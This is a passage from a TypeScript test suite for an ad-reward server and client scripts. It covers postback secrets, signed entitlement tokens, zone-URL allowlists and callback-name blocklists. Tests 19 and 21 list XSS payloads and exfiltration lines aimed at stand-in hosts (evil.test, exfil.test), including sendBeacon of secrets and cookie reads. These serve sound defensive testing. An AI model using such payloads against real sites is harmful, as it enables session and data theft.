    headers: { 'Content-Type': 'application/json', 'x-admin-token': 'test-admin-secret-123' },
    body: JSON.stringify({ network: 'monetag', enabled: true, showFn: 'show_11226634' }),
  });

  try {
    const pbDev = 'reward-dev-postback-03';
    const startRes = await fetch(`${baseUrl}/api/rewards/start`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ deviceId: pbDev, network: 'monetag' }),
    });
    const startJson = await startRes.json() as any;
    assert.equal(startJson.ok, true);

    const badPb = await fetch(`${baseUrl}/api/rewards/postback`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json', 'x-postback-secret': 'wrong-secret' },
      body: JSON.stringify({ nonce: startJson.data.nonce, network: 'monetag' }),
    });
    assert.equal(badPb.status, 401);

    const okPb = await fetch(`${baseUrl}/api/rewards/postback`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json', 'x-postback-secret': 'monetag-postback-test-secret' },
      body: JSON.stringify({ nonce: startJson.data.nonce, network: 'monetag' }),
    });
    assert.equal(okPb.status, 200);
    const row = get(`SELECT status FROM reward_sessions WHERE nonce = ?`, startJson.data.nonce) as any;
    assert.equal(row?.status, 'verified');
  } finally {
    await fetch(`${baseUrl}/admin/rewards/toggle`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json', 'x-admin-token': 'test-admin-secret-123' },
      body: JSON.stringify({ network: 'monetag', enabled: false, showFn: null }),
    });
  }
});

test('14. rewardAds.js client flow: uses real Monetag sponsor flow (no simulator), early cancel grants nothing; completion calls enterVipMode()', async () => {
  assert.equal(/runSimulatedTestWatch|Simulated Rewarded|mrs-reward-sim-modal/i.test(rewardAdsSource), false, 'rewardAds.js must not contain any simulator');

  const createdEls: Record<string, any> = {};
  const openedUrls: string[] = [];
  let claimCalls = 0;
  let intervalCb: any = null;
  let enterVipCalls = 0;
  const storageMap = new Map<string, string>([['mrs_device_id', 'sandbox-reward-dev-123']]);

  const makeEl = (tag: string, id = '') => {
    const el: any = {
      tagName: tag.toUpperCase(),
      id,
      style: {},
      textContent: '',
      _innerHTML: '',
      parentNode: { removeChild: () => {} },
      setAttribute: () => {},
      onclick: null,
    };
    Object.defineProperty(el, 'innerHTML', {
      get: () => el._innerHTML,
      set: (val: string) => {
        el._innerHTML = val;
        if (val.includes('mrs-reward-cancel')) {
          createdEls['mrs-reward-cancel'] = { onclick: null };
        }
        if (val.includes('mrs-reward-timer')) {
          createdEls['mrs-reward-timer'] = { textContent: '' };
        }
        if (val.includes('mrs-reward-status-title')) {
          createdEls['mrs-reward-status-title'] = { textContent: '' };
        }
        if (val.includes('mrs-reward-status-desc')) {
          createdEls['mrs-reward-status-desc'] = { textContent: '' };
        }
        if (val.includes('mrs-reward-open-link')) {
          const linkEl: any = { attrs: {}, onclick: null, setAttribute: (k: string, v: string) => { linkEl.attrs[k] = v; } };
          createdEls['mrs-reward-open-link'] = linkEl;
        }
      },
    });
    if (id) createdEls[id] = el;
    return el;
  };

  // Verify default disabled state (Rule 6: hidden when Monetag rewarded is disabled)
  const disabledSandbox: any = {
    console, Date, Math, JSON, Promise, Error, parseInt, URL,
    setTimeout: () => 1, clearTimeout: () => {}, setInterval: () => 2, clearInterval: () => {},
    CustomEvent: class CustomEvent { type: string; detail: any; constructor(t: string, o?: any) { this.type = t; this.detail = o?.detail; } },
    addEventListener: () => {}, dispatchEvent: () => true,
    MRS_AD_STATE: 'free',
    MRS_ADS_CONFIG: { apiBaseUrl: '', testMode: true, monetag: { rewarded: { enabled: false, snippet: null, showFn: null } } },
    __MRS_ADS_SERVER_CONFIG: { testMode: true, monetag: { rewardedEnabled: false }, rewards: { cooldownMinutes: 180, anyRewardedAvailable: false } },
    MRS_ADS: { state: () => 'free', enterVipMode: () => {}, refresh: async () => 'free' },
    localStorage: { getItem: () => null, setItem: () => {}, removeItem: () => {} },
    document: { readyState: 'complete', body: { appendChild: () => {} }, createElement: () => makeEl('div'), getElementById: () => null, addEventListener: () => {} },
    fetch: async () => ({ ok: false, status: 404, json: async () => ({}) }),
  };
  disabledSandbox.window = disabledSandbox;
  vm.runInNewContext(rewardAdsSource, disabledSandbox, { filename: 'rewardAds.js' });
  assert.equal(disabledSandbox.MRS_REWARD_ADS.isAvailable().available, false);

  let popupBlocked = false;
  const sandbox: any = {
    console,
    Date,
    Math,
    JSON,
    Promise,
    Error,
    parseInt,
    URL,
    setTimeout: () => 1,
    clearTimeout: () => {},
    setInterval: (fn: any) => {
      intervalCb = fn;
      return 2;
    },
    clearInterval: () => {},
    open: (url: string) => {
      openedUrls.push(String(url));
      return popupBlocked ? null : { closed: false };
    },
    CustomEvent: class CustomEvent { type: string; detail: any; constructor(t: string, o?: any) { this.type = t; this.detail = o?.detail; } },
    addEventListener: () => {},
    dispatchEvent: () => true,
    MRS_AD_STATE: 'free',
    MRS_ADS_CONFIG: { apiBaseUrl: '', testMode: true, monetag: { rewarded: { enabled: true } } },
    __MRS_ADS_SERVER_CONFIG: { testMode: true, monetag: { rewardedEnabled: true }, rewards: { cooldownMinutes: 180, anyRewardedAvailable: true } },
    MRS_ADS: {
      state: () => sandbox.MRS_AD_STATE,
      enterVipMode: () => {
        enterVipCalls += 1;
        sandbox.MRS_AD_STATE = 'vip';
      },
      refresh: async () => sandbox.MRS_AD_STATE,
    },
    localStorage: {
      getItem: (k: string) => (storageMap.has(k) ? storageMap.get(k)! : null),
      setItem: (k: string, v: string) => { storageMap.set(k, String(v)); },
      removeItem: (k: string) => { storageMap.delete(k); },
    },
    document: {
      readyState: 'complete',
      body: { appendChild: (el: any) => { if (el.id) createdEls[el.id] = el; } },
      createElement: (tag: string) => makeEl(tag),
      getElementById: (id: string) => createdEls[id] || null,
      addEventListener: () => {},
    },
    fetch: async (url: string) => {
      if (url.includes('/api/rewards/start')) {
        return {
          ok: true,
          status: 200,
          json: async () => ({
            ok: true,
            data: {
              nonce: 'a'.repeat(48),
              network: 'monetag',
              minWatchMs: 2000,
              rewardUrl: 'https://uplcm.com/4/11226634',
            },
          }),
        };
      }
      if (url.includes('/api/rewards/claim')) {
        claimCalls += 1;
        return {
          ok: true,
          status: 200,
          json: async () => ({
            ok: true,
            data: { token: 'signed-reward-token', plan: 'reward1h', expiresAt: new Date(Date.now() + 3600_000).toISOString() },
          }),
        };
      }
      return { ok: false, status: 404, json: async () => ({ ok: false }) };
    },
  };
  sandbox.window = sandbox;

  vm.runInNewContext(rewardAdsSource, sandbox, { filename: 'rewardAds.js' });

  // Case A: User cancels Monetag sponsor watch before completion -> rejects & 0 claim calls
  const cancelPromise = sandbox.MRS_REWARD_ADS.startAndWatch('monetag');
  await new Promise((r) => setTimeout(r, 20));
  assert.ok(openedUrls.some((u) => u === 'https://uplcm.com/4/11226634'), 'Should open real Monetag sponsor URL');
  assert.equal(createdEls['mrs-reward-open-link']?.attrs?.href, 'https://uplcm.com/4/11226634');
  assert.ok(createdEls['mrs-reward-cancel']?.onclick);
  createdEls['mrs-reward-cancel'].onclick();
  await assert.rejects(cancelPromise, /closed before completion/i);
  assert.equal(claimCalls, 0);
  assert.equal(enterVipCalls, 0);

  // Case B: Popup blocked -> timer pauses until user clicks sponsor link
  popupBlocked = true;
  intervalCb = null;
  const blockedThenClickedPromise = sandbox.MRS_REWARD_ADS.startAndWatch('monetag');
  await new Promise((r) => setTimeout(r, 20));
  assert.equal(intervalCb, null, 'Countdown must not start if popup was blocked before link engagement');
  assert.ok(typeof createdEls['mrs-reward-open-link']?.onclick === 'function');
  createdEls['mrs-reward-open-link'].onclick();
  assert.ok(typeof intervalCb === 'function', 'Countdown starts once user clicks sponsor link');
  intervalCb();
  intervalCb();
  const entBlocked = await blockedThenClickedPromise;
  assert.equal(entBlocked.plan, 'reward1h');
  assert.equal(claimCalls, 1);
  assert.equal(enterVipCalls, 1);

  // Case C: Normal tab open -> resets state and verifies second clean completion
  popupBlocked = false;
  sandbox.MRS_AD_STATE = 'free';
  storageMap.delete('mrs_vip_entitlement');
  storageMap.delete('shahintv_adfree_activation');
  storageMap.delete('mrs_reward_just_unlocked');
  intervalCb = null;
  const okPromise = sandbox.MRS_REWARD_ADS.startAndWatch('monetag');
  await new Promise((r) => setTimeout(r, 20));
  assert.ok(typeof intervalCb === 'function');
  intervalCb();
  intervalCb();
  const ent = await okPromise;
  assert.equal(ent.plan, 'reward1h');
  assert.equal(claimCalls, 2);
  assert.equal(enterVipCalls, 2);
  assert.equal(storageMap.get('mrs_reward_just_unlocked'), '1');
});

test('15. rewardAds.js crypto-random device ID & secure global callback resolution (no prototype chain access)', async () => {
  const storageMap = new Map<string, string>();
  let capturedDeviceId = '';
  let sdkThisBound = false;
  let sdkCallCount = 0;

  const makeLiveSandbox = (rewardedShowFn: string) => {
    const sb: any = {
      console, Date, Math, JSON, Promise, Error, parseInt, Uint8Array, URL,
      crypto: webcrypto,
      setTimeout: () => 1, clearTimeout: () => {}, setInterval: () => 2, clearInterval: () => {},
      CustomEvent: class CustomEvent { type: string; detail: any; constructor(t: string, o?: any) { this.type = t; this.detail = o?.detail; } },
      addEventListener: () => {}, dispatchEvent: () => true,
      MRS_AD_STATE: 'free',
      MRS_ADS_CONFIG: { apiBaseUrl: '', testMode: false, monetag: { rewarded: { enabled: true } } },
      __MRS_ADS_SERVER_CONFIG: {
        testMode: false,
        monetag: { rewardedEnabled: true, rewardedShowFn },
        rewards: { cooldownMinutes: 180, anyRewardedAvailable: true },
      },
      MRS_ADS: {
        state: () => sb.MRS_AD_STATE,
        enterVipMode: () => { sb.MRS_AD_STATE = 'vip'; },
        refresh: async () => sb.MRS_AD_STATE,
      },
      MonetagSDK: {
        tag: 'ok',
        show(this: any, onComplete: () => void) {
          sdkThisBound = this === sb.MonetagSDK && this.tag === 'ok';
          sdkCallCount += 1;
          onComplete();
        },
      },
      localStorage: {
        getItem: (k: string) => (storageMap.has(k) ? storageMap.get(k)! : null),
        setItem: (k: string, v: string) => { storageMap.set(k, String(v)); },
        removeItem: (k: string) => { storageMap.delete(k); },
      },
      document: {
        readyState: 'complete',
        body: { appendChild: () => {} },
        createElement: () => ({ style: {}, setAttribute: () => {}, innerHTML: '' }),
        getElementById: () => null,
        addEventListener: () => {},
      },
      fetch: async (url: string, init?: any) => {
        if (url.includes('/api/rewards/start')) {
          const body = JSON.parse(init?.body || '{}');
          capturedDeviceId = body.deviceId;
          return {
            ok: true,
            status: 200,
            json: async () => ({ ok: true, data: { nonce: 'b'.repeat(48), network: 'monetag', minWatchMs: 100 } }),
          };
        }
        if (url.includes('/api/rewards/claim')) {
          return {
            ok: true,
            status: 200,
            json: async () => ({
              ok: true,
              data: { token: 'signed-live-reward-tok', plan: 'reward1h', expiresAt: new Date(Date.now() + 3600_000).toISOString() },
            }),
          };
        }
        return { ok: false, status: 404, json: async () => ({ ok: false }) };
      },
    };
    sb.window = sb;
    return sb;
  };

  // Blocked prototype/built-in/case-spoofed paths must never resolve
  for (const blockedPath of ['__proto__.constructor', 'Eval', 'Object', 'DOMTarget.show']) {
    storageMap.clear();
    capturedDeviceId = '';
    const blockedSb = makeLiveSandbox(blockedPath);
    blockedSb.Node = class MockNode {};
    blockedSb.DOMTarget = new blockedSb.Node();
    blockedSb.DOMTarget.show = () => {};
    vm.runInNewContext(rewardAdsSource, blockedSb, { filename: 'rewardAds.js' });
    await assert.rejects(blockedSb.MRS_REWARD_ADS.startAndWatch('monetag'), /not configured/i);
    assert.match(capturedDeviceId, /^[0-9a-f]{48}$/);
  }

  // Valid namespaced MonetagSDK.show resolves own-property with receiver intact
  storageMap.clear();
  capturedDeviceId = '';
  const validSb = makeLiveSandbox('MonetagSDK.show');
  vm.runInNewContext(rewardAdsSource, validSb, { filename: 'rewardAds.js' });
  const ent = await validSb.MRS_REWARD_ADS.startAndWatch('monetag');
  assert.equal(ent.plan, 'reward1h');
  assert.equal(sdkThisBound, true);
  assert.equal(sdkCallCount, 1);
  assert.match(capturedDeviceId, /^[0-9a-f]{48}$/);
});

test('16. Device ID sanitization and CSPRNG token generation/verification enforce strict formats', async () => {
  assert.equal(sanitizeDeviceId('short-id'), null);
  assert.equal(sanitizeDeviceId('bad\nid\rwith-crlf-12345'), null);
  assert.equal(sanitizeDeviceId({ toString: () => 'valid-object-device-123' }), null);
  assert.equal(sanitizeDeviceId('  valid_device-id_12345  '), 'valid_device-id_12345');

  const badStartRes = await fetch(`${baseUrl}/api/rewards/start`, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({ deviceId: 'short', network: 'monetag' }),
  });
  assert.equal(badStartRes.status, 400);
  const badStartJson = await badStartRes.json() as any;
  assert.equal(badStartJson.error.code, 'invalid_device');

  // CSPRNG jti + iat ensure consecutive tokens with identical logical claims differ
  const futureExp = Math.floor(Date.now() / 1000) + 3600;
  const tokA = signToken({ v: 1, cid: 1, dev: 'abc123def456', plan: '1m', exp: futureExp });
  const tokB = signToken({ v: 1, cid: 1, dev: 'abc123def456', plan: '1m', exp: futureExp });
  assert.notEqual(tokA, tokB);

  const verifiedA = verifyToken(tokA);
  assert.ok(verifiedA);
  assert.match(String(verifiedA.jti), /^[0-9a-f]{24}$/);
  assert.equal(typeof verifiedA.iat, 'number');

  // Malformed token formats rejected by verifyToken
  assert.equal(verifyToken(`${tokA}.extra`), null);
  assert.equal(verifyToken('not!valid.base64url!'), null);
  assert.equal(verifyToken(null as any), null);

  // checkEntitlement rejects invalid deviceId even with valid token
  const badEnt = checkEntitlement({ token: activeVipToken, deviceId: 'bad' });
  assert.equal(badEnt.ok, false);
  assert.equal(badEnt.code, 'invalid_token');
});

test('17. Centralized Monetag IDs/zones and granular ad caps persist via admin API with strict bounds validation', async () => {
  // Verify GET /api/ads/config exposes centralized zones & caps
  const initialRes = await fetch(`${baseUrl}/api/ads/config`);
  assert.equal(initialRes.status, 200);
  const initialJson = await initialRes.json() as any;
  assert.equal(initialJson.data.monetag.verificationId, MONETAG_DEFAULT_VERIFICATION_ID);
  assert.equal(initialJson.data.monetag.vignetteZoneId, '11242067');
  assert.equal(initialJson.data.monetag.interstitialZoneId, MONETAG_DEFAULT_INTERSTITIAL_ZONE_ID);
  assert.equal(initialJson.data.monetag.popunderZoneId, '11226634');
  assert.equal(initialJson.data.monetag.vignette.url, 'https://uplcm.com/4/11242067');
  assert.equal(initialJson.data.monetag.interstitial.url, 'https://uplcm.com/4/11242067');
  assert.equal(initialJson.data.monetag.popunder.url, 'https://uplcm.com/4/11226634');
  assert.equal(initialJson.data.monetag.zones.length, MONETAG_CANONICAL_ZONES.length);
  assert.equal(initialJson.data.monetag.caps.interstitialCooldownMs, 180_000);
  assert.equal(initialJson.data.monetag.caps.interstitialMaxPerDay, 12);

  // Reject out-of-range caps & invalid verification/zone IDs
  const badCapRes = await fetch(`${baseUrl}/api/admin/ads/config`, {
    method: 'PUT',
    headers: { 'Content-Type': 'application/json', 'x-admin-token': 'test-admin-secret-123' },
    body: JSON.stringify({ monetag: { caps: { popunderMaxPerDay: 999 } } }),
  });
  assert.equal(badCapRes.status, 400);
  assert.equal(((await badCapRes.json()) as any).error.code, 'invalid_ad_cap');

  const badVerRes = await fetch(`${baseUrl}/api/admin/ads/config`, {
    method: 'PUT',
    headers: { 'Content-Type': 'application/json', 'x-admin-token': 'test-admin-secret-123' },
    body: JSON.stringify({ monetag: { verificationId: 'bad!' } }),
  });
  assert.equal(badVerRes.status, 400);
  assert.equal(((await badVerRes.json()) as any).error.code, 'invalid_verification_id');

  const badZoneRes = await fetch(`${baseUrl}/api/admin/ads/config`, {
    method: 'PUT',
    headers: { 'Content-Type': 'application/json', 'x-admin-token': 'test-admin-secret-123' },
    body: JSON.stringify({ monetag: { interstitialZoneId: 'bad zone!' } }),
  });
  assert.equal(badZoneRes.status, 400);
  assert.equal(((await badZoneRes.json()) as any).error.code, 'invalid_zone_id');

  // Update granular caps and centralized zone IDs cleanly
  const updateRes = await fetch(`${baseUrl}/api/admin/ads/config`, {
    method: 'PUT',
    headers: { 'Content-Type': 'application/json', 'x-admin-token': 'test-admin-secret-123' },
    body: JSON.stringify({
      monetag: {
        vignetteZoneId: '9912130',
        interstitialZoneId: '11242744',
        popunderZoneId: '11683565',
        caps: {
          popunderCooldownMinutes: 45,
          popunderMaxPerDay: 2,
          interstitialCooldownSeconds: 240,
          interstitialMaxPerDay: 5,
          pushDelaySeconds: 90,
          pushMinVisits: 3,
          pushDeclineDays: 14,
          emptySlotCollapseMs: 2500,
        },
        rewarded: { zoneId: '11242067' },
      },
    }),
  });
  assert.equal(updateRes.status, 200);
  const updatedRes = await fetch(`${baseUrl}/api/ads/config`);
  const updatedJson = await updatedRes.json() as any;
  assert.equal(updatedJson.data.monetag.vignetteZoneId, '9912130');
  assert.equal(updatedJson.data.monetag.vignette.url, 'https://uplcm.com/4/9912130');
  assert.equal(updatedJson.data.monetag.interstitialZoneId, '11242744');
  assert.equal(updatedJson.data.monetag.interstitial.url, 'https://uplcm.com/4/11242744');
  assert.equal(updatedJson.data.monetag.popunderZoneId, '11683565');
  assert.equal(updatedJson.data.monetag.caps.popunderCooldownMs, 45 * 60_000);
  assert.equal(updatedJson.data.monetag.caps.popunderMaxPerDay, 2);
  assert.equal(updatedJson.data.monetag.caps.interstitialCooldownMs, 240_000);
  assert.equal(updatedJson.data.monetag.caps.interstitialMaxPerDay, 5);
  assert.equal(updatedJson.data.monetag.caps.pushDelayMs, 90_000);
  assert.equal(updatedJson.data.monetag.caps.pushMinVisits, 3);
  assert.equal(updatedJson.data.monetag.caps.pushDeclineDays, 14);
  assert.equal(updatedJson.data.monetag.caps.emptySlotCollapseMs, 2500);

  // Restore defaults cleanly
  await fetch(`${baseUrl}/api/admin/ads/config`, {
    method: 'PUT',
    headers: { 'Content-Type': 'application/json', 'x-admin-token': 'test-admin-secret-123' },
    body: JSON.stringify({
      monetag: {
        vignetteZoneId: '11242067',
        interstitialZoneId: '11242067',
        popunderZoneId: '11226634',
        caps: {
          popunderCooldownMinutes: 30,
          popunderMaxPerDay: 3,
          interstitialCooldownSeconds: 180,
          interstitialMaxPerDay: 12,
          pushDelaySeconds: 60,
          pushMinVisits: 2,
          pushDeclineDays: 30,
          emptySlotCollapseMs: 4000,
        },
        rewarded: { zoneId: null },
      },
    }),
  });
});

test('18. Expanded forbidden rewarded callback blocklist blocks DOM/network/timer/dunder sinks & native built-ins', async () => {
  const expandedBlocked = [
    'queueMicrotask',
    'requestAnimationFrame',
    'BroadcastChannel',
    'cookieStore',
    'sendBeacon',
    '__defineGetter__',
    '__lookupSetter__',
    '__custom_dunder__',
    'document.body',
    'document.createElement',
    'innerHTML',
    'history.pushState',
    'navigator.clipboard',
    'Object.getOwnPropertyDescriptor',
    'AsyncFunction',
    '_',
    '$$',
    'serviceWorker.register',
  ];

  for (const candidate of expandedBlocked) {
    assert.equal(isValidShowFnIdentifier(candidate), false, `Expected ${candidate} to be blocked`);
    assert.throws(() => sanitizeShowFn(candidate), /Rewarded callback name/i);
  }
  assert.equal(isValidShowFnIdentifier('show_11226634'), true);
  assert.equal(isValidShowFnIdentifier('MonetagSDK.rewarded.show'), true);

  // rewardAds.js must also refuse any function whose toString contains [native code]
  const storageMap = new Map<string, string>();
  const nativeFnSandbox: any = {
    console, Date, Math, JSON, Promise, Error, parseInt, Uint8Array,
    crypto: webcrypto,
    setTimeout: () => 1, clearTimeout: () => {}, setInterval: () => 2, clearInterval: () => {},
    CustomEvent: class CustomEvent { type: string; detail: any; constructor(t: string, o?: any) { this.type = t; this.detail = o?.detail; } },
    addEventListener: () => {}, dispatchEvent: () => true,
    MRS_AD_STATE: 'free',
    MRS_ADS_CONFIG: { apiBaseUrl: '', testMode: false, monetag: { rewarded: { enabled: true } } },
    __MRS_ADS_SERVER_CONFIG: {
      testMode: false,
      monetag: { rewardedEnabled: true, rewardedShowFn: 'customNativeAlias' },
      rewards: { cooldownMinutes: 180, anyRewardedAvailable: true },
    },
    customNativeAlias: Math.max,
    MRS_ADS: { state: () => 'free', enterVipMode: () => {}, refresh: async () => 'free' },
    localStorage: {
      getItem: (k: string) => (storageMap.has(k) ? storageMap.get(k)! : null),
      setItem: (k: string, v: string) => { storageMap.set(k, String(v)); },
      removeItem: (k: string) => { storageMap.delete(k); },
    },
    document: { readyState: 'complete', body: { appendChild: () => {} }, createElement: () => ({ style: {}, setAttribute: () => {}, innerHTML: '' }), getElementById: () => null, addEventListener: () => {} },
    fetch: async () => ({ ok: true, status: 200, json: async () => ({ ok: true, data: { nonce: 'c'.repeat(48), network: 'monetag', minWatchMs: 100 } }) }),
  };
  nativeFnSandbox.window = nativeFnSandbox;
  vm.runInNewContext(rewardAdsSource, nativeFnSandbox, { filename: 'rewardAds.js' });
  await assert.rejects(nativeFnSandbox.MRS_REWARD_ADS.startAndWatch('monetag'), /not configured/i);
});

test('19. Dynamic zone URL validation, getter descriptor blocking, and snippet security filters', async () => {
  // Zone URL allowlist checks
  assert.equal(isSafeMonetagZoneUrl('https://uplcm.com/4/11226634'), true);
  assert.equal(isSafeMonetagZoneUrl('https://sub.monetag.com/tag.min.js'), true);
  assert.equal(isSafeMonetagZoneUrl('http://uplcm.com/4/11226634'), false);
  assert.equal(isSafeMonetagZoneUrl('https://evil.example/4/11226634'), false);
  assert.equal(isSafeMonetagZoneUrl('https://user:pass@uplcm.com/4/11226634'), false);
  assert.equal(isSafeMonetagZoneUrl('javascript:alert(1)'), false);

  // Newly added forbidden built-in / DOM / observer identifiers
  for (const extraBlocked of ['structuredClone', 'escape', 'WebAssembly', 'getComputedStyle', 'MutationObserver']) {
    assert.equal(isValidShowFnIdentifier(extraBlocked), false);
    assert.throws(() => sanitizeShowFn(extraBlocked), /Rewarded callback name/i);
  }

  // Enhanced sanitizeRewardedSnippet filters
  for (const badSnippet of [
    '<svg onload=alert(1)>',
    'var x = document.cookie;',
    'fetch("https://exfil.test")',
    'el.innerHTML = "<img src=x>"',
    'localStorage.getItem("tok")',
    'import("https://evil.test/x.js")',
  ]) {
    assert.throws(() => sanitizeRewardedSnippet(badSnippet), /disallowed inline/i);
  }
  assert.equal(
    sanitizeRewardedSnippet('<script src="https://uplcm.com/4/11226634" data-zone="11226634"></script>'),
    '<script src="https://uplcm.com/4/11226634" data-zone="11226634"></script>'
  );

  // rewardAds.js must reject accessor (getter/setter) traps before reading property
  let getterTriggered = false;
  const getterStorage = new Map<string, string>();
  const getterSandbox: any = {
    console, Date, Math, JSON, Promise, Error, parseInt, Uint8Array,
    crypto: webcrypto,
    setTimeout: () => 1, clearTimeout: () => {}, setInterval: () => 2, clearInterval: () => {},
    CustomEvent: class CustomEvent { type: string; detail: any; constructor(t: string, o?: any) { this.type = t; this.detail = o?.detail; } },
    addEventListener: () => {}, dispatchEvent: () => true,
    MRS_AD_STATE: 'free',
    MRS_ADS_CONFIG: { apiBaseUrl: '', testMode: false, monetag: { rewarded: { enabled: true } } },
    __MRS_ADS_SERVER_CONFIG: {
      testMode: false,
      monetag: { rewardedEnabled: true, rewardedShowFn: 'MonetagSDK.trapped' },
      rewards: { cooldownMinutes: 180, anyRewardedAvailable: true },
    },
    MonetagSDK: {},
    MRS_ADS: { state: () => 'free', enterVipMode: () => {}, refresh: async () => 'free' },
    localStorage: {
      getItem: (k: string) => (getterStorage.has(k) ? getterStorage.get(k)! : null),
      setItem: (k: string, v: string) => { getterStorage.set(k, String(v)); },
      removeItem: (k: string) => { getterStorage.delete(k); },
    },
    document: { readyState: 'complete', body: { appendChild: () => {} }, createElement: () => ({ style: {}, setAttribute: () => {}, innerHTML: '' }), getElementById: () => null, addEventListener: () => {} },
    fetch: async () => ({ ok: true, status: 200, json: async () => ({ ok: true, data: { nonce: 'd'.repeat(48), network: 'monetag', minWatchMs: 100 } }) }),
  };
  Object.defineProperty(getterSandbox.MonetagSDK, 'trapped', {
    configurable: true,
    enumerable: true,
    get() {
      getterTriggered = true;
      return () => {};
    },
  });
  getterSandbox.window = getterSandbox;
  vm.runInNewContext(rewardAdsSource, getterSandbox, { filename: 'rewardAds.js' });
  await assert.rejects(getterSandbox.MRS_REWARD_ADS.startAndWatch('monetag'), /not configured/i);
  assert.equal(getterTriggered, false);
});

test('20. ad-manager.js dynamically syncs interstitial zones & enforces interstitial cooldown/daily caps', async () => {
  const storageMap = new Map<string, string>();
  const injectedScripts: Array<{ src: string; attrs: Record<string, string> }> = [];
  const dispatchedEvents: string[] = [];

  const createManagerSandbox = (interstitialMaxPerDay: number) => {
    injectedScripts.length = 0;
    const sb: any = {
      console, Date, Math, JSON, Promise, Error, parseInt, URL, Blob,
      setTimeout: () => 1, clearTimeout: () => {}, setInterval: () => 2, clearInterval: () => {},
      CustomEvent: class CustomEvent { type: string; detail: any; constructor(t: string, o?: any) { this.type = t; this.detail = o?.detail; } },
      addEventListener: () => {},
      dispatchEvent: (ev: any) => {
        dispatchedEvents.push(ev?.type || '');
        return true;
      },
      MRS_AD_STATE: 'free',
      MRS_ADS: { state: () => 'free', _trackLoadedScript: () => {} },
      MRS_ADS_CONFIG: {
        apiBaseUrl: '',
        testMode: false,
        monetag: {
          verificationId: 'fa9656182dbc7301dcd9a2326441dcf3',
          showRegularAds: true,
          directZones: [{ id: 'uplcm-11226634', zoneId: '11226634', url: 'https://uplcm.com/4/11226634', label: 'Z1' }],
          interstitial: {
            zoneId: '11242067',
            url: 'https://uplcm.com/4/11242067',
            scriptSrc: 'https://uplcm.com/4/interstitial-tag.js',
            inlineSnippet: null,
          },
          vignette: {
            zoneId: '11242067',
            url: 'https://uplcm.com/4/11242067',
            scriptSrc: null,
            inlineSnippet: null,
          },
        },
        caps: { interstitialCooldownMs: 180000, interstitialMaxPerDay },
      },
      navigator: { language: 'en-US', userAgent: 'Mozilla/5.0' },
      location: { pathname: '/', hash: '' },
      innerWidth: 1280,
      localStorage: {
        getItem: (k: string) => (storageMap.has(k) ? storageMap.get(k)! : null),
        setItem: (k: string, v: string) => { storageMap.set(k, String(v)); },
        removeItem: (k: string) => { storageMap.delete(k); },
      },
      sessionStorage: {
        getItem: () => null,
        setItem: () => {},
      },
      document: {
        readyState: 'complete',
        documentElement: { getAttribute: () => null },
        body: {
          appendChild: (el: any) => {
            if (el.tagName === 'SCRIPT') injectedScripts.push({ src: el.src, attrs: el.attributes });
          },
        },
        querySelector: () => null,
        querySelectorAll: () => [],
        getElementById: () => null,
        createElement: (tag: string) => ({
          tagName: tag.toUpperCase(),
          attributes: {} as Record<string, string>,
          style: {},
          setAttribute(k: string, v: string) { this.attributes[k] = String(v); },
          getAttribute(k: string) { return this.attributes[k] || null; },
        }),
        addEventListener: () => {},
      },
      fetch: async (url: string) => {
        if (url.includes('/api/ads/config')) {
          return {
            ok: true,
            status: 200,
            json: async () => ({
              ok: true,
              data: {
                formats: { banner: true, sticky: false, popunder: false, interstitial: true, push: false },
                testMode: false,
                monetag: {
                  verificationId: 'fa9656182dbc7301dcd9a2326441dcf3',
                  interstitialZoneId: '11242744',
                  interstitial: { zoneId: '11242744', url: 'https://uplcm.com/4/11242744' },
                  zones: [
                    { id: 'uplcm-11242744', zoneId: '11242744', url: 'https://uplcm.com/4/11242744', label: 'Dynamic Safe' },
                    { id: 'bad-zone', zoneId: '99999999', url: 'https://malicious.invalid/bad', label: 'Unsafe' },
                  ],
                  showRegularAds: true,
                  caps: { interstitialCooldownMs: 180000, interstitialMaxPerDay },
                },
              },
            }),
          };
        }
        return { ok: true, status: 200, json: async () => ({ ok: true }) };
      },
    };
    sb.window = sb;
    vm.runInNewContext(adManagerSource, sb, { filename: 'ad-manager.js' });
    return sb;
  };

  // Case A: maxPerDay === 0 prevents interstitial script injection
  storageMap.clear();
  createManagerSandbox(0);
  await new Promise((r) => setTimeout(r, 25));
  assert.equal(injectedScripts.length, 0);

  // Case B: valid cap allows 1st interstitial injection with dynamic interstitialZoneId ('11242744'), filters out unsafe zone
  storageMap.clear();
  const sb = createManagerSandbox(2);
  await new Promise((r) => setTimeout(r, 25));
  assert.equal(injectedScripts.length, 1);
  assert.equal(injectedScripts[0].attrs['data-zone'], '11242744');
  assert.equal(sb.MRS_ADS_CONFIG.monetag.directZones.length, 1);
  assert.equal(sb.MRS_ADS_CONFIG.monetag.directZones[0].zoneId, '11242744');
  assert.ok(dispatchedEvents.includes('mrs_ads_config_loaded'));

  // Calling MRS_ADS_REFRESH_CONFIG immediately during active cooldown preserves cap enforcement
  await sb.MRS_ADS_REFRESH_CONFIG();
  const hist = JSON.parse(storageMap.get('mrs_ads_interstitial_hist') || '{}');
  assert.equal(hist.count, 1);
});

test('21. Enhanced reward snippet sanitization rejects obfuscated/DOM/external-host payloads and enforces CSP/interstitial sync', async () => {
  const maliciousSnippets = [
    '<script src="https://evil.test/payload.js"></script>',
    '<script src="http://uplcm.com/4/11226634"></script>',
    '<script src="https://uplcm.com/4/11226634">alert(1)</script>',
    '<script src="https://uplcm.com/4/11226634" onload="alert(1)"></script>',
    '<img src=x onerror=alert(1)>',
    '<math><mi><svg onload=alert(1)>',
    '<base href="https://evil.test/">',
    '&#x6a;avascript:alert(1)',
    '\\u0065val("alert(1)")',
    'window["loc"+"ation"] = "https://evil.test"',
    'setTimeout("alert(1)", 0)',
    'navigator.sendBeacon("https://evil.test", "secret")',
    'new WebSocket("wss://evil.test")',
    '(1).constructor.constructor("alert(1)")()',
    'String.fromCharCode(97,108,101,114,116)',
    'atob("YWxlcnQoMSk=")',
    '<!-- sneaky --><script>alert(1)</script>',
    '<script src="https://uplcm.com/4/11226634" data-zone="bad zone!"></script>',
  ];

  for (const payload of maliciousSnippets) {
    assert.throws(() => sanitizeRewardedSnippet(payload), /Rewarded snippet/i, `Should reject: ${payload}`);
    const apiRes = await fetch(`${baseUrl}/api/admin/ads/config`, {
      method: 'PUT',
